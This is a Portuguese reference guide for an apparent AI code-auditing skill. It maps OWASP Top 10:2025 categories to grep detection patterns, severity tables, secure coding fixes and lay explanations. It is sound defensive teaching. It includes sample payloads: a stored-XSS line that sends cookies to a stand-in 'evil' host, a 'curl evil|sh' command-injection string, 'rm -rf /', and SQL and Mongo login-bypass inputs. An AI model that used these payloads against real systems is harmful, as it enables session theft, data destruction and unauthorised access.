# Código (SAST) — OWASP Top 10 + injeções

> Consultado por: auditor-dados. Fonte: estudo-base 04 (OWASP API Security Top 10 2023 citado) + **OWASP Top 10:2025** (edição vigente; lista conferida em 2026-12-12), OWASP Cheat Sheet Series (XSS Prevention, DOM XSS, SQL Injection Prevention, Injection Prevention, OS Command Injection Defense, Deserialization, CSRF Prevention, Clickjacking Defense, Prototype Pollution Prevention, GraphQL, Mass Assignment), CWE Top 25 (CWE-79, 89, 78, 943, 502, 918, 22, 352, 915, 1321, 1333). Complementa `ai-vibe-coding.md` itens 8, 9, 19, 20 (referenciados por número, não repetidos). **Numeração A01–A10 = edição 2025** (tabela principal abaixo). Relatórios antigos usam a numeração 2021: use a nota de mapeamento 2021→2025 logo após a tabela e, em qualquer caso, reporte pelo **nome** da categoria, não só pelo número. (fonte oficial conferida em 2026-12-12: https://top10.owasp.org/2025/)

## Princípio operacional

**Todo dado que vem de fora (formulário, login, URL, header, cookie, JSON, arquivo, webhook, resposta de IA) é hostil até prova em contrário.** Injeção acontece quando esse dado é *misturado* com código: vira SQL, vira comando do sistema, vira HTML/JS no navegador. A defesa não é "limpar" a entrada com regex — é **manter dado e código separados**: query parametrizada, array de argumentos, escape no ponto de saída conforme o contexto (HTML, atributo, URL, JS).

**Limite desta análise:** o SAST aqui é estático — ele aponta **suspeita** (um sink perigoso alimentado por algo que *parece* vir do usuário). **A confirmação dinâmica** ("o script colocado no campo de login realmente executa?") é feita pelo **MODO C** da skill: `references/testes-ativos.md` + `scripts/testar-ataques.py`, que envia payloads controlados contra ambiente autorizado. Todo achado de injeção/XSS sem confirmação dinâmica sai marcado `suspeita — confirmar no MODO C`.

## Respondendo "a skill pega script colocado em campo de login/formulário?"

Sim, em duas camadas: (1) **estática (aqui)** — rastreia o campo (`req.body.email`, `formData.get('nome')`, `request.form[...]`) até onde ele é exibido ou consultado e acusa se cai em sink perigoso sem escape/parametrização; (2) **dinâmica (MODO C)** — injeta `<script>`, `"><img src=x onerror=...>`, `' OR '1'='1`, `{"$ne":null}` e verifica a resposta. Os três cenários clássicos:
- **XSS refletido:** login devolve "Usuário `<valor digitado>` não encontrado" sem escape → script roda na hora para quem clicar num link preparado.
- **XSS armazenado:** campo "nome" do cadastro/contato salva `<img src=x onerror=fetch('//evil?c='+document.cookie)>` e o painel admin exibe → roda no navegador do **administrador** (blind XSS — o atacante nunca vê a tela, mas rouba a sessão do admin).
- **Injeção no login:** senha `' OR '1'='1' --` (SQL) ou `{"$ne": null}` (Mongo) → entra sem saber a senha.

## O que procurar no código

### XSS — sinks perigosos (CWE-79)
```bash
grep -rnE 'dangerouslySetInnerHTML|\.innerHTML\s*=|\.outerHTML\s*=|insertAdjacentHTML|document\.write(ln)?\(' src/
grep -rnE 'v-html=|\{@html |\[innerHTML\]|bypassSecurityTrust(Html|Url|Script)' src/      # Vue, Svelte, Angular
grep -rnE '\{!!.*!!\}|\|\s*safe\b|mark_safe\(|Markup\(|autoescape\s+(off|false)' .         # Blade, Jinja, Django, Flask
grep -rnE '<%-|\{\{\{[^}]+\}\}\}|html_safe|raw\(' .                                         # EJS, Handlebars, Rails
grep -rnE '\.(html|append|prepend|after|before)\(\s*[a-zA-Z_$]' src/                         # jQuery com variável
grep -rnE '\beval\(|new Function\(|set(Timeout|Interval)\(\s*["`'"'"']' src/              # JS executando string
grep -rnE 'href=\{[^}]*\}|location(\.href)?\s*=\s*[a-zA-Z_$]|window\.open\(' src/          # javascript: URL / redirect
grep -rnE 'addEventListener\(\s*["'"'"']message' src/                                       # postMessage sem checar origin
```
**Fontes DOM** (XSS baseado em DOM, que nunca passa pelo servidor): `location.hash`, `location.search`, `URLSearchParams`, `document.referrer`, `window.name`, `event.data` de `postMessage`, `localStorage`. Fonte DOM chegando em sink acima = DOM XSS.
**Href com `javascript:`:** `<a href={user.site}>` aceita `javascript:alert(1)` em HTML puro e em React antigo. Comportamento do React, por versão:
- **React 18.3 e anteriores:** só emite `console.error` em desenvolvimento ("A future version of React will block javascript: URLs"); o link continua funcionando em produção — vulnerável.
- **React 19:** `href`/`src` com `javascript:` são **bloqueados**: o React troca o valor por `javascript:throw new Error('React has blocked a javascript: URL as a security precaution.')` (o clique não executa o código do atacante). O guia de upgrade lista isso como "Error for javascript URLs in `src` and `href`".
- **O que o bloqueio NÃO cobre** (continua sendo achado): `window.location = url` / `window.open(url)` com valor do usuário, `dangerouslySetInnerHTML`, HTML vindo de Markdown/CMS/LLM, URLs `data:` e outros esquemas, e qualquer app ainda em React ≤18. A checagem do React é uma rede de segurança, não validação.
- Regra do auditor: validar o esquema por **allow-list** (`https:`/`mailto:`) antes de usar URL do usuário em `href`, `src`, `location` ou `window.open`, independentemente da versão do React.
(fonte oficial conferida em 2026-12-12: https://react.dev/blog/2024/04/25/react-19-upgrade-guide e código do React em https://github.com/facebook/react/blob/v19.0.0/packages/react-dom-bindings/src/shared/sanitizeURL.js vs. https://github.com/facebook/react/blob/v18.3.1/packages/react-dom/src/shared/sanitizeURL.js)
**Markdown e conteúdo de IA:** `marked`/`markdown-it` com `html: true` e saída de LLM renderizada como HTML também são sinks.

### SQL injection (CWE-89)
```bash
grep -rnE '(query|execute|raw|exec)\(\s*[`"'"'"'].*(\$\{|\+\s*[a-zA-Z_])' src/     # template string/concatenação
grep -rnE '\$queryRawUnsafe|\$executeRawUnsafe|sequelize\.query\(`|knex\.raw\(`' src/
grep -rnE 'f"(SELECT|INSERT|UPDATE|DELETE)|"%s".*%|\.format\(.*(SELECT|WHERE)' --include=*.py .
grep -rnE '\.rpc\(|\.or\(`|\.filter\(`' src/        # Supabase: filtros montados com string do usuário
```
Inclui `ORDER BY ${coluna}` e nome de tabela vindo do usuário (parametrização não cobre identificador → allow-list).

### NoSQL injection (CWE-943) — bypass de login do Mongo
```js
// VULNERÁVEL: body JSON {"email":"admin@x.com","password":{"$ne":null}}  → acha o admin sem senha
const user = await User.findOne({ email: req.body.email, password: req.body.password })
// Também via query string: ?password[$ne]=x  (parsers como qs viram objeto)
```
```bash
grep -rnE 'find(One)?\(\s*\{[^}]*req\.(body|query|params)' src/      # objeto do usuário direto no filtro
grep -rnE '\$where|\$function|mapReduce|\$accumulator' src/           # JS executado no servidor do banco
grep -rnE '\$regex.*req\.' src/                                       # regex do usuário: enumeração + ReDoS
```
Operadores perigosos vindos de JSON: `$ne`, `$gt`, `$gte`, `$lt`, `$in`, `$nin`, `$regex`, `$exists`, `$where`, `$expr`. Senha nunca deveria ser comparada no filtro — buscar por email e comparar hash com `bcrypt.compare`/`argon2.verify` (ver ITEM 2 sobre não fazer auth própria).

### Command injection (CWE-78)
```bash
grep -rnE 'child_process|exec\(|execSync\(|spawn\([^)]*shell:\s*true' src/
grep -rnE 'os\.system|os\.popen|subprocess\.[a-z_]+\(.*shell\s*=\s*True|commands\.getoutput' --include=*.py .
grep -rnE 'shell_exec|system\(|passthru|proc_open|popen|`\$' --include=*.php .
grep -rnE 'Runtime\.getRuntime\(\)\.exec|ProcessBuilder' --include=*.java .
```
Alerta quando o comando é string com input (`exec(\`convert ${file} out.png\`)`) — `; rm -rf /`, `$(curl evil|sh)`, `` `id` `` executam.

### Outras injeções e A08 (Software or Data Integrity Failures)
`yaml.load(` sem `SafeLoader`, `pickle.loads`, `marshal`, `unserialize(` (PHP), `ObjectInputStream`, `node-serialize` (A08, CWE-502); `render_template_string(` / `Template(user)` (SSTI); `path.join(base, req.*)` sem normalizar (path traversal, CWE-22); `fetch(req.body.url)`/`axios.get(userUrl)` (SSRF, CWE-918); parser XML com entidades externas ligadas (XXE).

## Checks com severidade (OWASP Top 10:2025 — passar pelos 10 sempre; se não se aplica, dizer por quê)

Lista oficial OWASP Top 10:2025: A01 Broken Access Control · A02 Security Misconfiguration · A03 Software Supply Chain Failures · A04 Cryptographic Failures · A05 Injection · A06 Insecure Design · A07 Authentication Failures · A08 Software or Data Integrity Failures · A09 Security Logging and Alerting Failures · A10 Mishandling of Exceptional Conditions. (fonte oficial conferida em 2026-12-12: https://top10.owasp.org/2025/)

| Cat. (2025) | Check | Severidade |
|---|---|---|
| A01 Broken Access Control | Endpoint sem authz; IDOR (`/users/:id`, `/orders/:id` sem checar dono); permissão só na UI (ITEM 19); sem RLS (ITEM 9); mass assignment de campo privilegiado (`role`, `isAdmin`, `tenant_id`) | **CRÍTICO** |
| A01 Broken Access Control (SSRF, CWE-918 — era A10:2021) | Request a URL do usuário sem allow-list (acessa `169.254.169.254`, rede interna) | **CRÍTICO** |
| A01 Broken Access Control (CSRF, CWE-352) | Ação que muda estado, com sessão por cookie, sem token/Origin check/SameSite (ver seção CSRF abaixo) | **ALTO** |
| A02 Security Misconfiguration | `debug=True`/`NODE_ENV=development` em prod, stack trace na resposta, `X-Powered-By`, CSP ausente, GraphQL introspection aberta em prod, XXE habilitado (CWE-611) | **MÉDIO** |
| A03 Software Supply Chain Failures (ampliação de "Vulnerable and Outdated Components" 2021) | Dependência vulnerável/suspeita, lockfile ausente, dependency confusion, CI/build sem integridade → `references/dependencias.md` | conforme lá |
| A04 Cryptographic Failures | MD5/SHA1/SHA256 puro para senha; segredo/PII em texto puro; sem TLS interno | **CRÍTICO** |
| A05 Injection | SQL/NoSQL/command/LDAP com input concatenado (ITEM 8) | **CRÍTICO** |
| A05 Injection (XSS) | Input do usuário em sink perigoso sem escape/sanitização — armazenado ou em painel admin | **CRÍTICO** |
| A05 Injection (XSS) | Refletido ou DOM em página pública sem sessão sensível | **ALTO** |
| A06 Insecure Design | Lógica de negócio burlável: cupom sem uso único, preço/total vindo do cliente, quantidade negativa, pular etapa do checkout → regras detalhadas em `references/pagamentos.md` (família Produto) | **ALTO** (CRÍTICO se envolve dinheiro) / VALIDAÇÃO HUMANA |
| A07 Authentication Failures | Sessão não rotacionada após login (fixation), sem rate limit no login, enumeração de usuário pela mensagem de erro, login CSRF | **ALTO** |
| A08 Software or Data Integrity Failures | `eval` em JSON, `pickle`/`unserialize` de dado externo, update/CDN sem integridade (SRI), prototype pollution com gadget (ver seção abaixo) | **CRÍTICO** |
| A09 Security Logging and Alerting Failures | Ação privilegiada sem audit log (ITEM 20) → `references/logs.md`; log sem alerta (a categoria foi renomeada de "Monitoring" para "Alerting" em 2025) | **ALTO** |
| A10 Mishandling of Exceptional Conditions (categoria NOVA em 2025) | `catch {}` vazio; **fail-open** (erro na checagem de permissão/pagamento/assinatura resulta em "permitido"); exceção que vaza stack trace; erro não tratado que deixa transação pela metade | **ALTO** (fail-open em authz/pagamento = **CRÍTICO**; stack trace vazando = **MÉDIO**) — severidades propostas por esta skill, a OWASP não define severidade |

**Nota de mapeamento 2021 → 2025** (para ler relatórios antigos): A01:2021 Broken Access Control → **A01:2025** (mesma posição; **absorveu A10:2021 SSRF**) · A02:2021 Cryptographic Failures → **A04:2025** · A03:2021 Injection → **A05:2025** · A04:2021 Insecure Design → **A06:2025** · A05:2021 Security Misconfiguration → **A02:2025** (subiu de #5 para #2) · A06:2021 Vulnerable and Outdated Components → **A03:2025 Software Supply Chain Failures** (ampliada) · A07:2021 Identification and Authentication Failures → **A07:2025 Authentication Failures** (só o nome mudou) · A08:2021 → **A08:2025** (mesma) · A09:2021 Security Logging and Monitoring Failures → **A09:2025 Security Logging and Alerting Failures** · A10:2021 SSRF → dissolvida em A01:2025 · **A10:2025 Mishandling of Exceptional Conditions** é nova. A OWASP descreve "duas categorias novas e uma consolidação". (fonte oficial conferida em 2026-12-12: https://top10.owasp.org/2025/0x00_2025-Introduction/, https://top10.owasp.org/2025/A01_2025-Broken_Access_Control/, https://top10.owasp.org/2025/A10_2025-Mishandling_of_Exceptional_Conditions/) O mapa A04:2021→A06, A05:2021→A02 etc. foi montado a partir das posições citadas na introdução oficial; a OWASP não publica uma tabela única 2021→2025 nas páginas conferidas.

## Classes adicionais (checagem rápida)

Estas classes não têm uma linha própria na tabela do Top 10 mas aparecem em quase toda auditoria. Todo achado estático aqui também sai como `suspeita — confirmar no MODO C` quando houver ambiente autorizado.

### CSRF (CWE-352) — sessão por cookie + ação que muda estado
Só se aplica quando a autenticação é por **cookie enviado automaticamente pelo navegador**. API que exige `Authorization: Bearer` lido de JS (não cookie) não sofre CSRF clássico.
```bash
grep -rnE 'csurf|csrf|CsrfViewMiddleware|@csrf|SameSite|sameSite|Sec-Fetch-Site|req\.headers\.origin|headers\.get\(.origin' src/ middleware.* 2>/dev/null
grep -rnE 'app\.(get|all)\(.*(delete|remove|update|transfer|pay|logout|cancel)' src/        # mudança de estado via GET
grep -rnE 'cookies?\(\)\.set|res\.cookie\(|set_cookie\(' src/                               # cookie de sessão: SameSite/HttpOnly/Secure explícitos?
```
| Check | Severidade |
|---|---|
| Rota POST/PUT/PATCH/DELETE com sessão por cookie sem token CSRF **nem** checagem de `Origin`/`Sec-Fetch-Site` **nem** `SameSite` | **ALTO** (CRÍTICO se for troca de e-mail/senha, transferência, pagamento) |
| Ação que muda estado via **GET** (SameSite=Lax ainda envia o cookie em navegação GET de topo) | **ALTO** |
| Cookie de sessão sem `SameSite` explícito (depender do padrão do navegador) | **MÉDIO** |
| **Login CSRF** (formulário de login sem token: atacante loga a vítima na conta *dele* e depois lê o que ela digita, ex. cartão) | **MÉDIO** |
| Token CSRF em cookie "naive double-submit" sem assinatura ligada à sessão (injetável por subdomínio irmão) | **MÉDIO** |
| XSS presente na mesma origem (derrota qualquer defesa CSRF — corrigir o XSS primeiro) | ver tabela XSS |

Padrão correto (nesta ordem): (1) usar a proteção **nativa do framework** quando existir (ex.: Django `CsrfViewMiddleware`, Rails, Laravel; a OWASP prefere a proteção embutida a uma implementação própria) — confira na documentação do framework da versão em uso o que ele realmente cobre (ex.: proteção de Server Actions) [conferir na fonte oficial]; (2) token sincronizado por sessão ou *signed double-submit cookie* amarrado à sessão, enviado em header/corpo, nunca na URL; (3) `Sec-Fetch-Site` + `Origin` como camada extra (tratar `Origin: null` e header ausente como não confiável); (4) `SameSite=Lax` ou `Strict` **explícito** como defesa em profundidade (não substitui o token; é escopo de "site", então subdomínios irmãos continuam um risco); (5) nunca mudar estado em GET; (6) reautenticação para ações de alto risco.
```js
// Express: checagem de Origin como camada extra em rotas que mudam estado
const ORIGENS_OK = new Set(['https://app.meusite.com'])
app.use((req, res, next) => {
  if (['GET','HEAD','OPTIONS'].includes(req.method)) return next()
  const origem = req.get('Origin')                 // ausente ou "null" => não confiável
  if (!origem || !ORIGENS_OK.has(origem)) return res.status(403).end()
  next()
})
```
(fonte oficial conferida em 2026-12-12: https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)

### Clickjacking (frame-ancestors / X-Frame-Options)
Página que muda estado com um clique (confirmar compra, apagar conta, autorizar OAuth, painel admin) pode ser embutida num `<iframe>` invisível por outro site.
```bash
grep -rnE 'frame-ancestors|X-Frame-Options|frameguard|frame_options|helmet\(' . --include=*.{js,ts,mjs,json,toml,conf,yml,yaml,py,rb} 2>/dev/null
```
| Check | Severidade |
|---|---|
| Páginas autenticadas/que mudam estado sem `frame-ancestors` **nem** `X-Frame-Options` | **MÉDIO** (**ALTO** em tela de pagamento, consentimento OAuth e admin) |
| Uso de `X-Frame-Options: ALLOW-FROM` (diretiva obsoleta — navegador moderno ignora e fica **sem defesa**) | **MÉDIO** |
| "Frame buster" em JavaScript como única defesa (há bypasses públicos) | **MÉDIO** |
| `<meta http-equiv="X-Frame-Options">` (não funciona; tem de ser header HTTP) | **MÉDIO** |

Padrão correto: header de resposta `Content-Security-Policy: frame-ancestors 'none'` (ou `'self'`/lista de origens que realmente precisam embutir) **mais** `X-Frame-Options: DENY`/`SAMEORIGIN` como reforço. Se os dois existem, o navegador segue o CSP. `SameSite` não impede o enquadramento e não protege tela pública. (fonte oficial conferida em 2026-12-12: https://cheatsheetseries.owasp.org/cheatsheets/Clickjacking_Defense_Cheat_Sheet.html)

### Prototype pollution (JavaScript/Node, CWE-1321)
Acontece quando um merge recursivo ou "atribuição por caminho" aceita chaves do usuário como `__proto__`, `constructor` ou `prototype` e escreve em `Object.prototype`; depois qualquer objeto "herda" a propriedade do atacante (vira DOM XSS no cliente ou RCE/bypass de authz no servidor se existir um *gadget*).
```bash
grep -rnE '(merge|extend|assign|defaultsDeep|mergeWith|set|setWith|zipObject|deepmerge|lodash\.set)\(' src/ | grep -E 'req\.|body|query|params|JSON\.parse'
grep -rnE '\[[a-zA-Z_]+\]\s*\[[a-zA-Z_]+\]\s*=|obj\[(key|k|path)\]\s*=|for\s*\(.*in .*\)\s*\{?[^}]*\[' src/    # atribuição dinâmica de chave
grep -rnE '"(lodash|merge|deepmerge|merge-deep|mixin-deep|set-value|dot-prop|hoek|minimist|qs)"' package.json  # confira versão contra o banco OSV
```
| Check | Severidade |
|---|---|
| Merge/clone profundo ou `set(obj, caminho, valor)` com **chave/caminho vindo de JSON, query, body ou CLI do usuário**, sem bloquear `__proto__`/`constructor`/`prototype` | **ALTO** (CRÍTICO se há gadget alcançável: `child_process`, template engine, `isAdmin`, opções de `spawn`/`fetch`) |
| Biblioteca de merge/set com CVE de prototype pollution na versão do lockfile | conforme `dependencias.md` (confirmar no OSV, não de memória) |
| Objeto-dicionário `{}` usado como mapa com chave do usuário (usar `Map`) | **MÉDIO** |

Padrão correto: `Map`/`Set` para dados chaveados; `Object.create(null)` para dicionários; rejeitar chaves `__proto__`, `constructor`, `prototype` (allow-list de chaves por schema, ex.: zod `.strict()`); `Object.freeze(Object.prototype)` onde os testes permitirem; Node com `--disable-proto=delete` apenas como defesa em profundidade. Bloquear só `__proto__` não basta — `constructor.prototype` também contamina. (fonte oficial conferida em 2026-12-12: https://cheatsheetseries.owasp.org/cheatsheets/Prototype_Pollution_Prevention_Cheat_Sheet.html e https://portswigger.net/web-security/prototype-pollution)

### GraphQL
```bash
grep -rnE 'graphql|apollo|yoga|mercurius|type-graphql|nexus|strawberry|graphene' package.json requirements.txt pyproject.toml 2>/dev/null
grep -rnE 'introspection|graphiql|playground|depthLimit|costAnalysis|complexity|maxDepth|allowBatchedHttpRequests|persistedQueries' src/ 2>/dev/null
```
| Check | Severidade |
|---|---|
| Introspection/GraphiQL/Playground ligados em **produção** (e sugestões "Did you mean") | **MÉDIO** (entrega o mapa completo da API ao atacante) |
| Sem limite de **profundidade**, de **quantidade** (paginação obrigatória) nem de **custo** de query; sem timeout de execução | **ALTO** (DoS por query aninhada) |
| **Batching/alias abuse** liberado em operações sensíveis (login, OTP, cupom): 1.000 tentativas em 1 requisição HTTP furam o rate limit de rede | **ALTO** (CRÍTICO se for login/OTP) |
| Autorização só na query raiz; **sem checagem em cada resolver/campo/nó** (BOLA/BFLA/IDOR via `node(id:)`, relações aninhadas) | **CRÍTICO** |
| Erros com stack trace/SQL na resposta | **MÉDIO** |

Padrão correto: desligar introspection e GraphiQL em produção (ou restringir a consumidores aprovados); limitar profundidade, número de itens e custo; timeout de aplicação; limitar/desligar batching e aliases em campos sensíveis e aplicar rate limit **na camada de negócio**; autorização por objeto **e** por campo em todo resolver; mascarar erros. (fonte oficial conferida em 2026-12-12: https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html)

### ReDoS — regex de backtracking catastrófico (CWE-1333)
```bash
grep -rnE 'new RegExp\(|re\.compile\(|Regexp\.new\(|Pattern\.compile\(' src/ | grep -E 'req\.|input|query|body|param|user'
grep -rnE '\(([^()]*[+*]\)?)[+*]|\([^()|]*\|[^()|]*\)[+*]' src/    # grupo repetido contendo repetição: (a+)+ , (\w+\s?)* , (a|aa)+
grep -rnE '\$regex.*req\.' src/                                      # Mongo (já citado em NoSQL)
```
| Check | Severidade |
|---|---|
| **Regex montada com texto do usuário** (`new RegExp(req.query.q)`) — injeção de regex + ReDoS | **ALTO** (escapar o texto ou usar busca literal) |
| Regex "perigosa" (repetição aninhada `(a+)+$`, `([a-zA-Z]+)*$`, alternância sobreposta `(a|aa)+$`) aplicada a **entrada do usuário sem limite de tamanho** em rota pública | **ALTO** (a maioria dos motores de regex usa backtracking ingênuo; uma requisição pode travar o processo) |
| Regex de validação (e-mail, URL, CPF) copiada da internet sem teste com entrada longa quase-casando | **MÉDIO** |

Padrão correto: limitar o tamanho da entrada **antes** de aplicar a regex; exigir casamento do valor inteiro (`fullmatch`); evitar repetição aninhada e alternância sobreposta; usar motor sem backtracking (ex. RE2) ou *timeout* de regex quando a plataforma oferece; tratar timeout como falha de validação; nunca construir regex a partir de input sem escapar. (fonte oficial conferida em 2026-12-12: https://owasp.org/www-community/attacks/Regular_expression_Denial_of_Service_-_ReDoS e https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html)

### Mass assignment (CWE-915) — explícito
Framework liga automaticamente o JSON recebido ao objeto/linha e o atacante manda campos que você não previu (`role: "admin"`, `isAdmin`, `price`, `tenant_id`, `emailVerified`, `balance`).
```bash
grep -rnE '(create|update|updateOne|findOneAndUpdate|insert|upsert|save|set)\(\s*(\{\s*)?(\.\.\.)?req\.(body|query)' src/    # Prisma/Mongoose/Sequelize/knex/Supabase
grep -rnE 'Model\.(create|update)\(.*request\.(data|json|form)|\*\*request\.(data|json|POST)' --include=*.py .          # Django/Flask/SQLAlchemy
grep -rnE 'params\.permit!|\$guarded\s*=\s*\[\]|fillable' . 2>/dev/null                                                 # Rails permit! / Laravel guarded vazio
grep -rnE 'Object\.assign\([a-zA-Z_]+,\s*req\.body|\.\.\.req\.body' src/
```
| Check | Severidade |
|---|---|
| `req.body`/`request.json()` inteiro passado a `create`/`update`/`Object.assign`/spread, **sem allow-list** — e o modelo tem campo privilegiado (role, plano, preço, dono, tenant) | **CRÍTICO** |
| Mesmo padrão, mas só campos inofensivos hoje (vira CRÍTICO quando alguém adicionar coluna sensível) | **MÉDIO** |
| Lista de bloqueio (`$guarded`, `setDisallowedFields`) em vez de allow-list | **BAIXO** (esquece-se de bloquear o campo novo) |

Padrão correto: **DTO/schema** só com os campos editáveis (zod `.pick()`/`.strict()`, serializer, `permit(:a,:b)`, `$fillable`, `_.pick(body, ['nome','bio'])`); `role`, `tenant_id`, `owner_id`, `price` vêm do servidor/sessão, nunca do corpo. Allow-list continua exigindo checar se o usuário pode mexer **naquele** objeto (IDOR). (fonte oficial conferida em 2026-12-12: https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html)

### Dependency confusion (cadeia de suprimentos)
Pacote **interno/privado** cujo nome também pode ser registrado no registro público: o gerenciador instala a versão pública "mais nova" do atacante. Detalhes, greps e severidade em `references/dependencias.md` (check **D15**). Resumo: nomes internos sempre com **escopo** (`@suaempresa/pacote`) e escopo ligado ao registro privado no `.npmrc`.

## Padrão correto

```js
// SQL — parametrizado (pg / Prisma tagged template já parametriza)
await db.query('SELECT * FROM users WHERE email = $1', [email])
await prisma.$queryRaw`SELECT * FROM users WHERE email = ${email}`      // nunca $queryRawUnsafe
// Mongo — forçar tipo e bloquear operadores
const email = String(req.body.email), password = String(req.body.password)   // ou zod: z.string().email()
mongoose.set('sanitizeFilter', true)            // + express-mongo-sanitize para remover chaves com $ e .
const user = await User.findOne({ email }); const ok = user && await bcrypt.compare(password, user.hash)
// Comando — sem shell, argumentos em array
execFile('convert', [inputPath, 'out.png'])     // Python: subprocess.run(['convert', p, 'out.png'], shell=False)
// HTML — escapar por padrão; quando precisar de HTML do usuário, sanitizar
<p>{comentario}</p>                              // React escapa
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(html) }} />
const safeHref = /^(https?:|mailto:)/i.test(url) ? url : '#'
```
Camadas extras contra XSS: cookie de sessão `HttpOnly; Secure; SameSite`; **CSP** sem `unsafe-inline`/`unsafe-eval` (nonce); Trusted Types onde suportado; `X-Content-Type-Options: nosniff`.

## Antipadrões

- "Sanitizar" com regex que remove `<script>` — `<img onerror>`, `<svg onload>`, `javascript:` passam
- Escapar na **entrada** e salvar escapado (quebra dados e esquece outros contextos); escape é na **saída**
- Confiar que o ORM protege tudo e usar `raw`/`Unsafe` "só nessa query"
- Passar `req.body` inteiro como filtro do Mongo ou como `data` de update (mass assignment)
- Validação só no front-end (o atacante chama a API direto)
- Mensagem de login diferente para "usuário não existe" vs "senha errada"
- Tratar saída de LLM como confiável e renderizar como HTML/Markdown com HTML ligado

## Como explicar ao usuário leigo

- **XSS** [quando alguém escreve um código num campo do site — nome, comentário, login — e o site, em vez de mostrar como texto, *executa* esse código no navegador de quem abre a página]. É como um formulário de papel onde alguém escreve "ao ler isso, entregue as chaves do cofre" — e o funcionário obedece em vez de só ler.
- **Armazenado vs refletido** [armazenado fica salvo e atinge todo mundo que abre a tela, inclusive você no painel; refletido só atinge quem clica num link preparado]. Um é bilhete colado no mural; o outro é bilhete entregue em mãos.
- **SQL/NoSQL injection** [o atacante digita um pedaço de comando no campo e o banco de dados obedece]. É responder "qualquer senha serve" no campo senha — e o porteiro aceitar.
- **Command injection** [o texto digitado vira comando no computador do servidor]. É ditar o endereço da entrega e, junto, "e depois abra o cofre".
- **Insecure Design** [o código funciona, mas a regra do negócio deixa brecha]. Ex.: o cupom de 50% pode ser usado infinitas vezes, ou o preço vem do navegador do comprador.
- **CSRF** [um site malicioso faz o seu navegador, já logado, enviar um pedido ao site verdadeiro sem você perceber]. É alguém assinando um cheque em seu nome com a sua caneta enquanto você está distraído.
- **Clickjacking** [o site verdadeiro é escondido dentro de uma página falsa e você clica "sem querer" num botão dele]. É uma película transparente colada sobre o botão do caixa eletrônico.
- **Prototype pollution** [o atacante altera o "molde" que todos os objetos do programa copiam]. É trocar a forma de biscoito da fábrica: todo biscoito novo sai com o defeito.
- **ReDoS** [um texto montado de propósito faz uma conferência de formato travar o servidor]. É pedir ao porteiro para conferir um nome tão confuso que ele fica horas na checagem e a fila para.
- **Mass assignment** [o site aceita campos extras que você não previu, como "sou administrador"]. É preencher um formulário e o atendente carimbar também a linha que você mesmo escreveu à mão.
- **Fail-open** [quando o sistema dá erro, ele libera em vez de bloquear]. É a catraca que, ao quebrar, fica aberta para todo mundo.
- **Análise estática vs teste ativo** [estática lê o código e aponta "aqui parece perigoso"; o teste ativo (MODO C) tenta de verdade, de forma controlada]. Um é o engenheiro olhando a planta; o outro é o teste de impacto do carro.

## Fontes

- OWASP Top 10:2025 (A01–A10) — https://top10.owasp.org/2025/ (introdução com as mudanças: https://top10.owasp.org/2025/0x00_2025-Introduction/); OWASP Top 10:2021 só como referência de mapeamento
- OWASP Cheat Sheets: Cross Site Scripting Prevention, DOM based XSS Prevention, SQL Injection Prevention, Query Parameterization, Injection Prevention, OS Command Injection Defense, Deserialization, SSRF Prevention, Content Security Policy, Cross-Site Request Forgery Prevention, Clickjacking Defense, Prototype Pollution Prevention, GraphQL, Mass Assignment, Input Validation (regex/ReDoS)
- OWASP Community — Regular expression Denial of Service (ReDoS); PortSwigger Web Security Academy — Prototype pollution
- React 19 Upgrade Guide (https://react.dev/blog/2024/04/25/react-19-upgrade-guide) — bloqueio de `javascript:` em `href`/`src`
- OWASP WSTG — Testing for NoSQL Injection (operadores `$ne`/`$gt`/`$where`)
- MITRE CWE Top 25 — CWE-79, CWE-89, CWE-78, CWE-943, CWE-502, CWE-918, CWE-22
- Docs: React (`dangerouslySetInnerHTML`), Vue (`v-html`), Angular (DomSanitizer), Laravel Blade, Jinja2 autoescape, Mongoose `sanitizeFilter`, DOMPurify, Prisma raw queries
- `references/ai-vibe-coding.md` itens 2, 8, 9, 19, 20; `references/pagamentos.md`; `references/testes-ativos.md` + `scripts/testar-ataques.py` (MODO C)
